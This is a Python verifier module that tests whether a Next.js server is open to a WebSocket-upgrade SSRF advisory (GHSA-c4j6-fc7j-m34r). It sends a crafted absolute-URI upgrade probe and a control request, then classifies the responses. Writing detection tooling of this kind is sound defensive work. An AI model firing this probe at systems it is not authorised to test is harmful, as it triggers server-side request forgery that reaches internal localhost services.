"""GHSA-c4j6-fc7j-m34r / CVE-2026-44578 — Next.js WebSocket-upgrade SSRF.

The router-server upgrade handler proxies absolute-URI upgrade requests
without checking `finished` / `statusCode` from `resolveRoutes`. Because
`resolveRoutes` always trips the `normalizeRepeatedSlashes` branch on
`//` (which every absolute URI has), the proxy target ends up malformed
and `http-proxy` falls back to localhost:80/443 of the same host.

This is a single-probe version of the dedicated `verify-ghsa-c4j6-fc7j-m34r`
tool, designed to fit the unified verifier framework. For scan / enum /
proxy support use the standalone repo.

Detection model (in-band):
  - probe with `Upgrade: websocket` + absolute-URI request line
  - control with no Upgrade headers, same URI
  - probe response starts with `HTTP/1.x` AND differs from control
      -> vulnerable_proxy_succeeded (real exfil — co-located service answered)
  - probe response contains `Internal Server Error`
      -> vulnerable (bug fires but nothing on localhost)
  - probe + control identical
      -> front_end_intercepts (CDN/WAF/nginx blocks the absolute-URI)
  - probe empty / clean close
      -> patched
"""
from __future__ import annotations

import asyncio

from .base import (
    CVEVerifier,
    Result,
    build_http_request,
    parse_status_line,
    parse_target,
    raw_send,
)


def _build_upgrade_probe(host_header: str, probe_path: str) -> bytes:
    absolute_uri = "http:///" + probe_path.lstrip("/")
    return build_http_request(
        "GET", absolute_uri, host_header,
        headers={
            "Connection": "Upgrade",
            "Upgrade": "websocket",
            "Sec-WebSocket-Version": "13",
            "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
        },
    )


def _build_control_probe(host_header: str, probe_path: str) -> bytes:
    absolute_uri = "http:///" + probe_path.lstrip("/")
    return build_http_request(
        "GET", absolute_uri, host_header,
        headers={"Connection": "close"},
    )


def _first_line(s: str) -> str:
    return s.split("\r\n", 1)[0] if s else ""


def _responses_match(a: str, b: str) -> bool:
    if not a or not b:
        return False
    if _first_line(a) != _first_line(b):
        return False
    la, lb = len(a), len(b)
    return abs(la - lb) <= max(50, int(0.10 * max(la, lb)))


class Verifier(CVEVerifier):
    GHSA_ID = "GHSA-c4j6-fc7j-m34r"
    CVE = "CVE-2026-44578"
    TITLE = "Server-side request forgery via WebSocket upgrade"
    KIND = "ssrf"
    AFFECTED = ">=13.4.13 <15.5.16, >=16.0.0 <16.2.5"
    PATCHED = "15.5.16, 16.2.5"

    def verify(self, target: str) -> Result:
        try:
            host, port, is_tls, host_header = parse_target(target)
        except ValueError as e:
            return Result.error(self.GHSA_ID, self.CVE, target,
                                evidence=str(e))

        async def _run():
            probe = _build_upgrade_probe(host_header, "/x")
            control = _build_control_probe(host_header, "/x")
            p_resp, p_err = await raw_send(host, port, is_tls, probe,
                                           self.timeout, self.insecure)
            c_resp, _ = await raw_send(host, port, is_tls, control,
                                       self.timeout, self.insecure)
            return p_resp, c_resp, p_err

        try:
            probe_resp, control_resp, probe_err = asyncio.run(_run())
        except Exception as e:
            return Result.error(self.GHSA_ID, self.CVE, target,
                                evidence=f"connect error: {e}")
        if not probe_resp and probe_err:
            return Result.error(self.GHSA_ID, self.CVE, target,
                                evidence=f"probe failed: {probe_err}")

        # Front-end intercept FP guard
        if control_resp and _responses_match(probe_resp, control_resp):
            status, first = parse_status_line(probe_resp)
            return Result.front_end_intercepts(
                self.GHSA_ID, self.CVE, target,
                evidence=f"both probes returned identical {first!r}",
                extras={"front_end_first_line": first,
                        "front_end_status": status},
            )

        if not probe_resp:
            return Result.patched(self.GHSA_ID, self.CVE, target,
                                  evidence="empty response — likely patched "
                                  "or behind a proxy stripping Upgrade")

        if probe_resp.startswith("HTTP/1."):
            status, first = parse_status_line(probe_resp)
            return Result.vulnerable(
                self.GHSA_ID, self.CVE, target,
                evidence=f"upstream answered: {first!r}",
                impact_confirmed=True,
                confidence="certain",
                extras={"upstream_status": status, "upstream_first": first},
            )

        if "Internal Server Error" in probe_resp:
            return Result.vulnerable(
                self.GHSA_ID, self.CVE, target,
                evidence="received 'Internal Server Error' marker from "
                "Next's http-proxy error handler",
                impact_confirmed=False,
                confidence="firm",
            )

        return Result.inconclusive(
            self.GHSA_ID, self.CVE, target,
            evidence=f"unexpected response shape: {probe_resp[:120]!r}",
        )
